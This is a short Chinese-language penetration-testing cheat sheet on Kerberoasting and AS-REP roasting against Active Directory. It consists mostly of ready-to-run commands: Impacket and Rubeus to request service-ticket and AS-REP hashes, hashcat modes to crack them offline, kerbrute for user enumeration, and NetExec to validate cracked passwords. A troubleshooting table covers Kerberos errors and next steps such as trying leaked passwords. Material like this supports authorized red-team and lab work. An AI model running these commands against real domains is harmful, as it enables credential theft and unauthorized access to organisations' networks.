# Roasting

## Kerberoast

前提：域账号可查询 LDAP；目标服务账号有 SPN 且用 RC4/AES 可请求。

```bash
impacket-GetUserSPNs DOMAIN/USER:PASSWORD -dc-ip DC -request -outputfile spns.txt
# 或
rubeus kerberoast /outfile:spns.txt
```

输出格式：`$krb5tgs$23$*user$DOMAIN$spn*$...`

```bash
hashcat -m 13100 spns.txt WORDLIST -r rules/best64.rule
```

## AS-REP roasting

前提：账号 `DONT_REQ_PREAUTH` 属性置位。

```bash
impacket-GetNPUsers DOMAIN/ -dc-ip DC -usersfile users.txt -no-pass -outputfile asrep.txt
hashcat -m 18200 asrep.txt WORDLIST
```

无账号时先枚举用户：`kerbrute userenum`、LDAP 匿名查询、RID 遍历。

## 判定与失败分支

| 现象 | 含义 | 下一步 |
| --- | --- | --- |
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` | SPN 不存在 | 重新枚举 SPN |
| 返回 TGS 但哈希类型为 AES | 强加密 | 仍可爆破，字典要覆盖大小写与符号 |
| `KDC_ERR_PREAUTH_REQUIRED` | 开了预认证 | 走 Kerberoast 或口令面 |
| 爆破不中 | 口令强度 | 换规则、查已泄漏口令、转 ACL 路径 |

## 口令验证

```bash
# 拿到口令后先验证，再谈利用
nxc smb DC -u USER -p PASSWORD -d DOMAIN
```

爆破成功但登录失败：检查账号锁定策略、登录时段、工作站限制。
